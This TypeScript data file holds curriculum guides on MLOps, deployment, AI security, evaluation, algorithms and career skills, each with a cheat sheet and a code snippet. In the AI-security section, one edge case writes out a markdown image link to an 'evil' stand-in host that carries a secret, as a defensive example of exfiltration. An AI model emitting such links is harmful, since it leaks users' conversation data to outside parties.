import type { DeepPracticeGuide } from '../deepPractice.ts';

/**
 * AI Engineer Master Curriculum — Stages 13–16 (34 sub-topics)
 * 13. MLOps, Cloud and Deployment (13.1–13.10)
 * 14. AI Security, Evaluation and System Design (14.1–14.9)
 * 15. Software Engineering, DSA and Production Engineering (15.1–15.11)
 * 16. Continuous Professional Development (A–D)
 */
export const AI_GUIDES_PART4: Record<string, DeepPracticeGuide> = {
  // ── Stage 13: MLOps, Cloud & Deployment ────────────────────────────────────
  'aim-c-13-1': {
    keyParts: [
      { label: 'Core Dev Craft', detail: 'Git workflows (branch/rebase/PRs), Linux shell/permissions/processes, env configs (.env.example), clean modular structure, automated linting/tests.' },
    ],
    cheatSheet: ['Commit small atomic changes; never commit secrets or large binary model weights'],
    codeLabel: 'Essential Linux Triage Commands',
    codeSnippet: `ps aux | grep python
ss -tulpn | grep 8000
df -h && free -h && nvidia-smi`,
    dryRunSteps: ['Quickly checks running process, port listener, disk, RAM, and GPU health.'],
    edgeCases: ['Orphaned zombie processes holding GPU VRAM after crashes.'],
    interviewPoints: ['How do you diagnose a hanging service on a Linux VM with no GUI?'],
    miniProjectIdea: 'Set up a clean Python+TS repo template with ruff, mypy, pytest, and pre-commit hooks.',
  },
  'aim-c-13-2': {
    keyParts: [
      { label: 'AI Backend Essentials', detail: 'FastAPI (async, Pydantic schemas, SSE streaming), background job queues (Redis/Celery/BullMQ), auth/rate-limiting, health checks (/healthz, /readyz).' },
    ],
    cheatSheet: ['Never run 60s model inference synchronously inside a web thread without timeouts/streaming', 'Load models ONCE at startup lifespan — never per request!'],
    codeLabel: 'FastAPI Lifespan + SSE Streaming Endpoint',
    codeSnippet: `from fastapi import FastAPI
from fastapi.responses import StreamingResponse

app = FastAPI()

@app.get("/stream")
async def stream_tokens(q: str):
    async def gen():
        for chunk in ["Hello ", "from ", "AI!"]:
            yield f"data: {chunk}\\n\\n"
    return StreamingResponse(gen(), media_type="text/event-stream")`,
    dryRunSteps: ['Streams chunks immediately to cut perceived latency dramatically.'],
    edgeCases: ['Nginx/proxy buffering disables SSE unless X-Accel-Buffering: no is set.'],
    interviewPoints: ['Compare REST polling, SSE streaming, and WebSockets for AI chat apps.'],
    miniProjectIdea: 'Build a FastAPI inference service with JWT auth, rate limits, SSE streaming, and /readyz.',
  },
  'aim-c-13-3': {
    keyParts: [
      { label: 'Container Craft', detail: 'Multi-stage builds, slim base images, pinned dependencies, layer caching (copy requirements BEFORE code), non-root USER, .dockerignore.' },
    ],
    cheatSheet: ['Always copy pyproject.toml/package.json first so code edits reuse dependency layers'],
    codeLabel: 'Slim Multi-Stage Python Dockerfile',
    codeSnippet: `FROM python:3.12-slim AS base
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY src/ ./src/
RUN useradd -m appuser && chown -R appuser /app
USER appuser
CMD ["uvicorn", "src.main:app", "--host", "0.0.0.0", "--port", "8000"]`,
    dryRunSteps: ['Non-root user shrinks blast radius; --no-cache-dir keeps image lean.'],
    edgeCases: ['Copying .env or .git into image leaks secrets into image layers!'],
    interviewPoints: ['Why use multi-stage Docker builds and non-root containers?'],
    miniProjectIdea: 'Containerize an ML/RAG API with docker-compose (API + Postgres/pgvector + Redis).',
  },
  'aim-c-13-4': {
    keyParts: [
      { label: 'MLOps Pillars', detail: 'Experiment tracking, data/model versioning, reproducible pipelines, model registry, drift monitoring (data + concept drift), rollback playbooks.' },
    ],
    cheatSheet: ['Pin data hash + code SHA + Docker image digest for 100% reproducible models'],
    codeLabel: 'Drift Monitoring Signals',
    codeSnippet: `# Input drift: PSI / KS-test on feature distributions
# Output drift: prediction ratio shift & confidence drop
# Ground-truth lag: track delayed business metrics too`,
    dryRunSteps: ['Catches silent degradation weeks before delayed ground-truth labels arrive.'],
    edgeCases: ['Silent upstream unit change (INR -> USD or sec -> ms) wrecking live inference.'],
    interviewPoints: ['Difference between data drift, covariate shift, and concept drift?'],
    miniProjectIdea: 'Simulate feature drift on a served model and trigger an automated alert report.',
  },
  'aim-c-13-5': {
    keyParts: [
      { label: 'Tooling Landscape', detail: 'MLflow / W&B (tracking & registry), DVC (data versioning), Airflow/Prefect (orchestration), Prometheus + Grafana + OpenTelemetry (observability).' },
    ],
    cheatSheet: ['Adopt minimal tooling that removes real pain — avoid over-engineering early stacks'],
    codeLabel: 'MLflow Run Logging Pattern',
    codeSnippet: `# with mlflow.start_run():
#     mlflow.log_params(cfg)
#     mlflow.log_metrics({"val_f1": f1, "p95_ms": p95})
#     mlflow.sklearn.log_model(pipe, "model")`,
    dryRunSteps: ['Every experiment ties hyperparams, metrics, and deployable artifacts together.'],
    edgeCases: ['Logging giant temporary checkpoints without retention policy fills storage quickly.'],
    interviewPoints: ['How do you organize an experiment tracking & model promotion workflow (dev -> staging -> prod)?'],
    miniProjectIdea: 'Track 5 runs in MLflow and promote the winning model version with notes.',
  },
  'aim-c-13-6': {
    keyParts: [
      { label: 'CI/CD for AI', detail: 'Lint + type-check + unit tests + eval golden-set gate + Docker build/scan + staged canary deploy + rollback.' },
    ],
    cheatSheet: ['Block merges when prompt/RAG eval pass-rate drops below baseline threshold'],
    codeLabel: 'GitHub Actions AI CI Stages',
    codeSnippet: `# 1. ruff + mypy/tsc + pytest
# 2. run lightweight golden eval suite (no flakiness)
# 3. build & push immutable tagged Docker image
# 4. deploy staging -> smoke test -> canary prod`,
    dryRunSteps: ['Separates fast deterministic tests from slower scheduled full evals.'],
    edgeCases: ['Flaky non-deterministic LLM evals breaking every PR — pin temp=0 & rubric assertions.'],
    interviewPoints: ['How does CI/CD for an AI/LLM product differ from traditional web CI/CD?'],
    miniProjectIdea: 'Add a GitHub Actions workflow running tests + prompt eval gate on pull requests.',
  },
  'aim-c-13-7': {
    keyParts: [
      { label: 'Cloud Core', detail: 'IAM least privilege, VPC/subnets/security groups, object storage (S3), managed Postgres, autoscaling, secret managers, cost budgets.' },
    ],
    cheatSheet: ['Tag all cloud GPU resources with owner/env and set auto-shutdown budgets!'],
    codeLabel: 'Least-Privilege IAM Checklist',
    codeSnippet: `# One role per service | No wildcard "*" actions | Short-lived tokens | No keys in git`,
    dryRunSteps: ['Limits damage if a single container or dependency is compromised.'],
    edgeCases: ['Publicly readable S3 buckets exposing training data or user uploads.'],
    interviewPoints: ['Design a secure cloud VPC layout for a web API, private DB, and GPU worker pool.'],
    miniProjectIdea: 'Write a cloud architecture diagram + cost estimate for 10k DAU AI app.',
  },
  'aim-c-13-8': {
    keyParts: [
      { label: 'Platform Choices', detail: 'AWS (EC2/ECS/EKS/S3/Bedrock/SageMaker), GCP (Cloud Run/GKE/Vertex), Azure (AI Foundry), serverless GPUs (Modal/RunPod).' },
    ],
    cheatSheet: ['Managed API / Cloud Run first -> scale to EKS/dedicated GPU clusters when unit economics demand it'],
    codeLabel: 'Deployment Platform Decision Rule',
    codeSnippet: `# Spiky traffic / MVP -> Cloud Run + managed LLM API
# Steady heavy inference -> reserved GPU cluster + vLLM`,
    dryRunSteps: ['Matches ops overhead strictly to team size and traffic shape.'],
    edgeCases: ['Forgetting egress & NAT gateway fees when estimating cloud bills.'],
    interviewPoints: ['Compare serverless GPU platforms vs Kubernetes GPU clusters.'],
    miniProjectIdea: 'Deploy a live containerized AI endpoint with HTTPS, secrets, and automated health checks.',
  },
  'aim-c-13-9': {
    keyParts: [
      { label: 'Safe Rollouts', detail: 'Blue-green deploys, canary traffic shifting (5% -> 25% -> 100%), shadow traffic mirroring, feature flags, instant rollback.' },
    ],
    cheatSheet: ['Shadow mode lets a new model/prompt see REAL prod traffic with zero user risk!'],
    codeLabel: 'Rollout Guardrails',
    codeSnippet: `# Auto-rollback if: error_rate > 1% OR p95_latency > 2x baseline OR eval_flag spike`,
    dryRunSteps: ['Protects users automatically during overnight releases.'],
    edgeCases: ['Irreversible DB migrations preventing safe rollback to previous container tag.'],
    interviewPoints: ['Compare blue-green, canary, and shadow deployments for replacing a live LLM model.'],
    miniProjectIdea: 'Add a feature-flag router splitting 10% shadow/canary traffic between two prompt versions.',
  },
  'aim-c-13-10': {
    keyParts: [
      { label: 'MLOps Capstone', detail: 'Ship one fully reproducible, containerized, CI-gated, observed AI service with automated rollback and cost dashboards.' },
    ],
    cheatSheet: ['Document runbook: how to restart, rollback, rotate keys, and inspect traces'],
    codeLabel: 'Production Runbook Sections',
    codeSnippet: `# 1. Architecture  2. SLOs/Alerts  3. Deploy & Rollback  4. Key Rotation  5. Incident FAQ`,
    dryRunSteps: ['Enables anyone on call to recover cleanly in minutes.'],
    edgeCases: ['Untested backups/rollbacks failing precisely during real outages.'],
    interviewPoints: ['Share a postmortem or production deployment lesson from your own project.'],
    miniProjectIdea: 'Publish a production-ready AI microservice with Docker, CI/CD, Grafana metrics, and runbook.',
  },

  // ── Stage 14: AI Security, Eval & System Design ────────────────────────────
  'aim-c-14-1': {
    keyParts: [
      { label: 'AI Threat Surface', detail: 'Data poisoning, model extraction, PII leakage, supply-chain compromised checkpoints (pickle exploits!), unauthorized tool execution.' },
    ],
    cheatSheet: ['Prefer safetensors over legacy .pkl/.pt checkpoints from untrusted sources'],
    codeLabel: 'Input PII Scrubbing Gate',
    codeSnippet: `import re
def redact_email_phone(text: str) -> str:
    text = re.sub(r"[\\w.+-]+@[\\w-]+\\.[\\w.-]+", "[EMAIL]", text)
    return re.sub(r"\\b\\d{10}\\b", "[PHONE]", text)`,
    dryRunSteps: ['Redacts obvious PII before sending text to external LLM APIs or storing logs.'],
    edgeCases: ['Regex alone misses contextual PII — combine with NER/DLP when regulated.'],
    interviewPoints: ['Why is loading untrusted PyTorch .pkl files dangerous? Arbitrary code execution via __reduce__.'],
    miniProjectIdea: 'Build a lightweight PII redaction middleware for outgoing LLM prompts and logs.',
  },
  'aim-c-14-2': {
    keyParts: [
      { label: 'OWASP Top 10 for LLMs', detail: 'Prompt injection, insecure output handling, sensitive info disclosure, excessive agency, vector/embedding poisoning, unbounded consumption (DoS/cost).' },
    ],
    cheatSheet: ['Assume the LLM WILL eventually be tricked — enforce auth, rate limits, and validation outside the model!'],
    codeLabel: 'Defense-in-Depth Layers',
    codeSnippet: `# Layer 1: Input size/rate limits & auth
# Layer 2: Prompt delimiting + least-privilege tools
# Layer 3: Output schema/XSS/SQL sanitization + HITL approvals
# Layer 4: Audit logging & anomaly alerts`,
    dryRunSteps: ['No single compromised layer can execute destructive unauthorized actions.'],
    edgeCases: ['Markdown image links `![x](https://evil/?secret=...)` exfiltrating context in chat UIs!'],
    interviewPoints: ['Name 5 OWASP LLM risks and the exact code-level mitigation for each.'],
    miniProjectIdea: 'Audit a sample RAG/agent app against OWASP LLM Top 10 and patch every finding.',
  },
  'aim-c-14-3': {
    keyParts: [
      { label: 'Responsible AI', detail: 'Bias & subgroup testing, transparency/citations, privacy/retention controls, consent, human escalation paths, regulatory awareness.' },
    ],
    cheatSheet: ['Measure accuracy/error rates across demographic/language subgroups, not only overall average'],
    codeLabel: 'Slice Evaluation Check',
    codeSnippet: `# Evaluate separately by language, region, query length, and new vs power users`,
    dryRunSteps: ['Reveals hidden 30% failure rates masked inside a clean 92% overall average.'],
    edgeCases: ['Retaining raw sensitive user prompts indefinitely without opt-out or TTL.'],
    interviewPoints: ['How do you test an AI feature for fairness and transparency before launch?'],
    miniProjectIdea: 'Write a 1-page model card documenting intended use, limits, slice metrics, and escalation path.',
  },
  'aim-c-14-4': {
    keyParts: [
      { label: 'Classical + Online Eval', detail: 'Offline golden sets, slice metrics, calibration (ECE/Brier), shadow testing, online A/B tests with guardrail metrics.' },
    ],
    cheatSheet: ['Always pair primary metric (conversion/task success) with guardrail metrics (latency, error, cost, complaints)'],
    codeLabel: 'Brier Calibration Check',
    codeSnippet: `import numpy as np
brier = float(np.mean((y_proba - y_true) ** 2))  # lower is better calibrated`,
    dryRunSteps: ['Rewards models whose predicted 0.8 probabilities actually happen ~80% of the time.'],
    edgeCases: ['High AUC with terrible probability calibration breaks downstream dollar risk scoring.'],
    interviewPoints: ['Why can offline eval gains fail to translate into online A/B wins?'],
    miniProjectIdea: 'Plot a reliability (calibration) curve and apply Platt/isotonic calibration.',
  },
  'aim-c-14-5': {
    keyParts: [
      { label: 'LLM Eval Strategy', detail: 'Deterministic assertions (JSON/regex/exact match) -> unit-tested LLM-as-judge rubrics (calibrated against human labels) -> human review of sampled production logs.' },
    ],
    cheatSheet: ['Always randomize A/B order in pairwise LLM judges to eliminate position bias!', 'Use binary PASS/FAIL rubrics — they beat noisy 1–10 ratings'],
    codeLabel: 'Pairwise Judge Bias Guard',
    codeSnippet: `# Score (A, B) AND (B, A); count win only if judge agrees in both orders!`,
    dryRunSteps: ['Eliminates the tendency of judge models to favor whichever option appears first.'],
    edgeCases: ['Using the exact same weak model to generate and judge its own subtle hallucinations.'],
    interviewPoints: ['What are the 3 biggest pitfalls of LLM-as-judge and how do you fix them?'],
    miniProjectIdea: 'Calibrate an LLM-as-judge rubric against 40 human-labeled examples and report agreement %. ',
  },
  'aim-c-14-6': {
    keyParts: [
      { label: 'AI Testing Pyramid', detail: 'Unit tests (parsers, prompt builders, tool guards) -> Integration (mocked LLM edge cases: timeout, malformed JSON, 429) -> Offline Eval Suite -> Live Canary.' },
    ],
    cheatSheet: ['Never make unit tests hit live paid LLM APIs in CI — mock responses cleanly'],
    codeLabel: 'Edge-Case Test Matrix',
    codeSnippet: `# Empty input | Huge 100k input | Injection payload | Non-English | Malformed JSON | API 429/timeout`,
    dryRunSteps: ['Catches 90% of production crashes deterministically for $0.00.'],
    edgeCases: ['Only testing happy-path English prompts leaves UI broken on real users.'],
    interviewPoints: ['How do you write reliable automated tests for non-deterministic AI features?'],
    miniProjectIdea: 'Add pytest coverage for parser edge cases, tool guards, rate-limit retries, and eval regressions.',
  },
  'aim-c-14-7': {
    keyParts: [
      { label: 'AI System Design Blueprint', detail: 'Clarify scale/SLOs/latency/cost -> Data & ingestion -> Model/RAG/Agent choice -> Caching & routing -> Safety & ACL -> Eval & observability -> Rollout.' },
      { label: 'Smart Routing & Caching', detail: 'Exact + semantic cache, small-model fast path -> frontier fallback, async queues for slow multi-step jobs.' },
    ],
    cheatSheet: ['Always do back-of-the-envelope QPS, token/sec, VRAM, and monthly $/user math!'],
    codeLabel: 'Cost Estimate Formula',
    codeSnippet: `# daily_cost = DAU * reqs_per_user * (in_tok * in_price + out_tok * out_price)`,
    dryRunSteps: ['Immediately exposes whether a design costs $200/month or $80,000/month.'],
    edgeCases: ['Forgetting multi-tenant data isolation or rate-limiting per user/org.'],
    interviewPoints: ['Design a production enterprise RAG copilot for 100k employees with strict ACL permissions.'],
    miniProjectIdea: 'Write 3 full 1-page AI System Design docs (RAG Copilot, Code Agent, Voice Assistant).',
  },
  'aim-c-14-8': {
    keyParts: [
      { label: 'Cost & Speed Playbook', detail: 'Model tiering/routing, prompt prefix caching, response caching, concise outputs, batch APIs, quantization, small fine-tuned specialists.' },
    ],
    cheatSheet: ['Output tokens usually cost 3–5x MORE than input tokens — keep replies crisp!'],
    codeLabel: 'Tiered Model Router Rule',
    codeSnippet: `# Simple classification/FAQ -> fast cheap model ($0.10/M)
# Complex multi-step synthesis -> frontier model ($3+/M)`,
    dryRunSteps: ['Routing 80% of traffic to fast tier cuts blended spend ~70% instantly.'],
    edgeCases: ['Aggressive semantic caching returning stale/wrong-user answers on personalized queries!'],
    interviewPoints: ['Your LLM bill just hit $50k/month — walk through your top 5 levers to cut it in half.'],
    miniProjectIdea: 'Profile one app’s token breakdown by step and cut total cost/latency by 40%+. ',
  },
  'aim-c-14-9': {
    keyParts: [
      { label: 'Evaluation & Design Capstone', detail: 'Combine threat model, golden eval set, slice metrics, judge calibration, cost model, and system design doc.' },
    ],
    cheatSheet: ['Prove reliability quantitatively — never ship on "looks good in 3 demos"'],
    codeLabel: 'Launch Readiness Sign-Off',
    codeSnippet: `# [x] Eval >= baseline  [x] Injection tested  [x] p95 SLO met  [x] Cost cap set  [x] Rollback ready`,
    dryRunSteps: ['Separates hobby demos from trustworthy production AI systems.'],
    edgeCases: ['Missing per-user spend cap allowing runaway abuse bills overnight.'],
    interviewPoints: ['Present the hardest reliability/security problem you solved in an AI system.'],
    miniProjectIdea: 'Publish a complete AI Evaluation + Security Hardening report for your flagship project.',
  },

  // ── Stage 15: Software Engineering, DSA & Production Engineering ───────────
  'aim-c-15-1': {
    keyParts: [
      { label: 'Problem-Solving Basics', detail: 'Clean decomposition, dry-run tracing, recursion/call stack, memory stack vs heap, bit manipulation basics.' },
    ],
    cheatSheet: ['Restate constraints (n, value bounds, memory, time) BEFORE writing any code'],
    codeLabel: 'Problem-Solving Loop',
    codeSnippet: `# 1. Clarify I/O & edge cases  2. Brute force + Big-O  3. Optimize pattern  4. Code cleanly  5. Dry-run`,
    dryRunSteps: ['Stops jumping blindly into buggy implementations under interview pressure.'],
    edgeCases: ['Integer overflow, empty input, off-by-one boundaries.'],
    interviewPoints: ['Explain stack vs heap memory and pass-by-object-reference vs pass-by-value.'],
    miniProjectIdea: 'Solve 15 foundational problems cleanly with documented time/space complexity.',
  },
  'aim-c-15-2': {
    keyParts: [
      { label: 'Core Data Structures', detail: 'Arrays/Strings, HashMaps/Sets, Linked Lists, Stacks/Queues/Monotonic Deque, Heaps, Trees/BST/Tries, Graphs, Union-Find (DSU).' },
    ],
    cheatSheet: ['Top-K / streaming median -> Heap | Prefix autocomplete -> Trie | Connected components -> DSU'],
    codeLabel: 'Data Structure Lookup Table',
    codeSnippet: `# HashMap: O(1) avg lookup | Balanced BST: O(log n) ordered ops
# Heap: O(1) min/max peek, O(log n) push/pop | DSU: ~O(α(n)) union/find`,
    dryRunSteps: ['Choosing the right DS collapses O(n²) brute force into O(n) or O(n log n).'],
    edgeCases: ['Hash collision degradation, disconnected graph components, skewed BSTs.'],
    interviewPoints: ['When do you choose a Heap vs sorted array vs balanced BST?'],
    miniProjectIdea: 'Implement LRU Cache (HashMap + doubly linked list) and DSU from scratch.',
  },
  'aim-c-15-3': {
    keyParts: [
      { label: 'Algorithmic Patterns', detail: 'Two pointers, sliding window, binary search on answer, prefix sums, BFS/DFS, Dijkstra/topo sort, backtracking, greedy, dynamic programming.' },
    ],
    cheatSheet: ['n <= 20 -> backtracking/bitmask | n <= 10^5 -> O(n log n) | Shortest unweighted path -> BFS'],
    codeLabel: 'DP State Transition Template',
    codeSnippet: `# 1. Define dp[i] in plain words  2. Base case  3. Transition  4. Iteration order  5. Answer`,
    dryRunSteps: ['Clear state definition makes every DP transition mechanical instead of guesswork.'],
    edgeCases: ['Using Dijkstra with negative edge weights (use Bellman-Ford instead).'],
    interviewPoints: ['Explain sliding window vs prefix sum + hashmap for subarray problems.'],
    miniProjectIdea: 'Master 3–4 canonical problems per pattern until you can write them bug-free in <15m.',
  },
  'aim-c-15-4': {
    keyParts: [
      { label: 'Complexity Analysis', detail: 'Big-O worst/amortized time, auxiliary space + recursion stack, master theorem intuition, benchmarking real constant factors.' },
    ],
    cheatSheet: ['Dynamic array append is O(1) amortized; string concat in a loop is O(n²) in immutable languages!'],
    codeLabel: 'Constraint-to-Complexity Guide',
    codeSnippet: `# n <= 1e6 -> O(n)  | n <= 1e5 -> O(n log n)  | n <= 5e3 -> O(n^2)  | n <= 20 -> O(2^n)`,
    dryRunSteps: ['Rough 10^8 ops/sec budget tells you immediately if your idea will TLE.'],
    edgeCases: ['Forgetting hidden O(k) string copy or slice cost inside loops.'],
    interviewPoints: ['Explain amortized O(1) growth of a dynamic vector/list.'],
    miniProjectIdea: 'Annotate time, space, and worst-case inputs on every solved DSA problem.',
  },
  'aim-c-15-5': {
    keyParts: [
      { label: 'Clean Design Principles', detail: 'DRY/KISS/YAGNI, SOLID basics, cohesion vs coupling, clear boundaries, defensive validation, readable naming, design patterns (Strategy, Factory, Adapter).' },
    ],
    cheatSheet: ['Prefer small composable functions with explicit types over clever abstractions'],
    codeLabel: 'Dependency Injection Benefit',
    codeSnippet: `# Pass client/repo into service constructor -> swap real DB/LLM for fake in unit tests!`,
    dryRunSteps: ['Decouples core logic from I/O, making testing and provider swaps effortless.'],
    edgeCases: ['Over-engineering premature factories for code that only ever has 1 implementation.'],
    interviewPoints: ['Give a real example where applying SOLID/DI made a feature easier to test and change.'],
    miniProjectIdea: 'Refactor one messy script into clean typed modules with injected dependencies and tests.',
  },
  'aim-c-15-6': {
    keyParts: [
      { label: 'Full-Stack Web Craft', detail: 'HTTP/REST semantics, auth (sessions/JWT/OAuth2), CORS/CSRF/XSS basics, state management, pagination, streaming UI, offline resilience.' },
    ],
    cheatSheet: ['Use cursor pagination for large live feeds; offset pagination degrades at deep pages'],
    codeLabel: 'Idempotent API Write Pattern',
    codeSnippet: `# POST /orders with header Idempotency-Key -> dedupe retries safely on flaky networks!`,
    dryRunSteps: ['Stops double-charges and duplicate records when mobile clients retry timed-out requests.'],
    edgeCases: ['Race conditions on concurrent optimistic UI updates.'],
    interviewPoints: ['Explain how you handle auth tokens, CSRF protection, and idempotent retries in a web app.'],
    miniProjectIdea: 'Build a clean full-stack AI app with streaming UI, auth, pagination, and error states.',
  },
  'aim-c-15-7': {
    keyParts: [
      { label: 'Database Internals', detail: 'ACID transactions, isolation levels, row locking vs MVCC, B-Tree/GIN/HNSW indexes, replication, sharding, pooling (PgBouncer), safe zero-downtime migrations.' },
    ],
    cheatSheet: ['Expand-and-contract migrations: add nullable -> backfill -> dual-write -> flip -> drop old'],
    codeLabel: 'Safe Zero-Downtime Column Rename',
    codeSnippet: `# 1. Add new_col  2. Dual-write both  3. Backfill old rows  4. Read new_col  5. Drop old_col`,
    dryRunSteps: ['Zero outage even while old and new app containers overlap during deploy.'],
    edgeCases: ['Running ALTER TABLE adding NOT NULL DEFAULT / unconcurrent index locks prod writes!'],
    interviewPoints: ['Explain ACID isolation levels and common concurrency bugs (dirty/phantom reads, lost updates).'],
    miniProjectIdea: 'Benchmark indexed vs unindexed queries and write a zero-downtime migration script.',
  },
  'aim-c-15-8': {
    keyParts: [
      { label: 'Distributed Systems', detail: 'Load balancing, caching (cache-aside, TTL, stampede), queues/pub-sub, rate limiting, consistent hashing, CAP tradeoffs, backpressure, circuit breakers.' },
    ],
    cheatSheet: ['Never cache without a TTL & invalidation plan | Always bound queues & retries with jitter'],
    codeLabel: 'Cache-Aside Pattern',
    codeSnippet: `# 1. GET key from Redis  2. Miss -> read DB  3. SET key EX ttl  4. Invalidate on write`,
    dryRunSteps: ['Protects the database during read spikes while keeping staleness bounded.'],
    edgeCases: ['Thundering herd/cache stampede when a hot key expires under 10k RPS.'],
    interviewPoints: ['Design a rate limiter (token bucket vs sliding window) backed by Redis.'],
    miniProjectIdea: 'Write architecture notes for URL shortener, Notification Queue, and Distributed Rate Limiter.',
  },
  'aim-c-15-9': {
    keyParts: [
      { label: 'Quality Engineering', detail: 'Unit/integration/contract/E2E tests, load testing (k6/Locust), chaos/failure injection, mutation/boundary checks, strict type checking.' },
    ],
    cheatSheet: ['Test critical user invariants & error paths — don’t chase vanity 100% line coverage'],
    codeLabel: 'Testing Pyramid Split',
    codeSnippet: `# ~70% fast unit | ~20% integration (real test DB) | ~10% critical E2E flows`,
    dryRunSteps: ['Keeps CI under a few minutes while catching real regressions reliably.'],
    edgeCases: ['Tests passing locally but failing in CI due to timezone/UTC assumptions or shared state.'],
    interviewPoints: ['How do you decide what deserves an integration test vs a unit test vs E2E?'],
    miniProjectIdea: 'Add k6 load test + integration test suite against ephemeral Postgres for your API.',
  },
  'aim-c-15-10': {
    keyParts: [
      { label: 'Production Reliability', detail: 'SLIs/SLOs/error budgets, golden signals (latency, traffic, errors, saturation), structured logs, distributed traces, incident response, blameless postmortems.' },
    ],
    cheatSheet: ['Every log line should include request_id/trace_id, user_id (hashed), latency_ms, and status'],
    codeLabel: 'Four Golden Signals',
    codeSnippet: `# 1. Latency (p50/p95/p99)  2. Traffic (RPS)  3. Errors (5xx/fail %)  4. Saturation (CPU/RAM/KV/DB pool)`,
    dryRunSteps: ['Spots 95% of outages within seconds before users flood support channels.'],
    edgeCases: ['Alert fatigue: paging humans on non-actionable CPU blips instead of user-visible SLO burn.'],
    interviewPoints: ['Walk through your first 10 minutes debugging a sudden p99 latency spike in production.'],
    miniProjectIdea: 'Instrument a service with OpenTelemetry traces, Prometheus metrics, and a concise SLO doc.',
  },
  'aim-c-15-11': {
    keyParts: [
      { label: 'Software+AI Integration', detail: 'Deliver production software where clean APIs, DB design, caching, testing, monitoring, and AI orchestration reinforce each other.' },
    ],
    cheatSheet: ['Treat AI calls as unreliable external network dependencies with timeouts, fallbacks, and budgets'],
    codeLabel: 'End-to-End Reliability Checklist',
    codeSnippet: `# Auth + Rate limit + Timeout + Circuit breaker + Trace ID + Eval gate + Runbook`,
    dryRunSteps: ['Ensures the whole product survives real traffic spikes and upstream model hiccups.'],
    edgeCases: ['Frontend spinning forever when an upstream LLM SSE stream drops mid-sentence.'],
    interviewPoints: ['Walk through the architecture and biggest technical tradeoff of your best shipped project.'],
    miniProjectIdea: 'Polish one flagship full-stack AI app with tests, load benchmark, telemetry, and live demo.',
  },

  // ── Stage 16: Continuous Professional Development (A–D) ────────────────────
  'aim-c-cpd-a': {
    keyParts: [
      { label: 'Technical Communication', detail: 'Write crisp RFCs/design docs, clear PR descriptions, executive summaries (problem -> decision -> tradeoff -> metric), and live demos.' },
    ],
    cheatSheet: ['Lead with the conclusion/recommendation in sentence 1 (BLUF: Bottom Line Up Front)'],
    codeLabel: 'Crisp Design Doc / RFC Outline',
    codeSnippet: `# 1. Context & Goal  2. Non-Goals  3. Proposed Design  4. Alternatives & Tradeoffs  5. Rollout & Metrics`,
    dryRunSteps: ['Lets busy engineers review architectural decisions in 3 minutes.'],
    edgeCases: ['Burying the real decision under 4 pages of background history.'],
    interviewPoints: ['Explain RAG or Transformers in 60 seconds to a non-technical stakeholder.'],
    miniProjectIdea: 'Write a clean 2-page technical blog post or RFC explaining one project architecture.',
  },
  'aim-c-cpd-b': {
    keyParts: [
      { label: 'Research Reading Loop', detail: '3-pass paper read: (1) Title/abstract/figs/conclusion -> (2) Core method & ablations -> (3) Re-implement key equations/benchmarks.' },
    ],
    cheatSheet: ['Always ask: What baseline did they beat? What is the latency/cost tradeoff? Does it generalize?'],
    codeLabel: 'Paper Note Template',
    codeSnippet: `# Problem | Key Idea (1 line) | Method | Best Ablation | Weakness | What I can build/test`,
    dryRunSteps: ['Turns passive paper skimming into lasting engineering intuition.'],
    edgeCases: ['Chasing hype tweets before checking benchmark leaks or compute assumptions.'],
    interviewPoints: ['Walk through one AI paper you read recently and implemented or critically evaluated.'],
    miniProjectIdea: 'Summarize 1 landmark paper/month and implement its core algorithm in <100 lines of Python.',
  },
  'aim-c-cpd-c': {
    keyParts: [
      { label: 'High-Signal Portfolio', detail: '2–3 deep deployed projects beat 15 toy tutorials. Include architecture diagram, eval numbers, tradeoffs, cost/latency, demo GIF/link, and clean README.' },
    ],
    cheatSheet: ['Every flagship repo must answer: What problem? How measured? What broke & how fixed?'],
    codeLabel: 'Flagship README Structure',
    codeSnippet: `# Problem -> Live Demo -> Architecture Diagram -> Key Results (Eval/Latency/Cost) -> Local Setup -> Next Steps`,
    dryRunSteps: ['Hiring managers decide in <45 seconds whether to read deeper.'],
    edgeCases: ['Broken live demo links, committed `.env` secrets, or zero eval numbers.'],
    interviewPoints: ['Which project are you most proud of and what would you redesign from scratch?'],
    miniProjectIdea: 'Upgrade your top 2 repos with architecture diagrams, eval tables, and 60s demo videos.',
  },
  'aim-c-cpd-d': {
    keyParts: [
      { label: 'Interview Pillars', detail: 'DSA/Coding, Python/ML/LLM Fundamentals, AI + Full-Stack System Design, Debugging/Live Code, Behavioral STAR Stories (impact & tradeoffs).' },
    ],
    cheatSheet: ['STAR: Situation (10%) -> Task (10%) -> Action (60%, use "I") -> Result (20%, numbers!)'],
    codeLabel: 'Weekly Interview Prep Loop',
    codeSnippet: `# 3x DSA patterns | 1x System Design mock | 2x AI/ML deep-dive drills | 1x STAR story aloud`,
    dryRunSteps: ['Balances speed, depth, communication clarity, and measurable impact stories.'],
    edgeCases: ['Memorizing answers verbatim instead of articulating tradeoffs when requirements shift.'],
    interviewPoints: ['Prepare 6 versatile STAR stories: conflict, ambiguity, hard bug, scaling win, failure learned, leadership.'],
    miniProjectIdea: 'Complete 3 timed mock interviews (coding + AI system design + behavioral) and track weak spots.',
  },
};
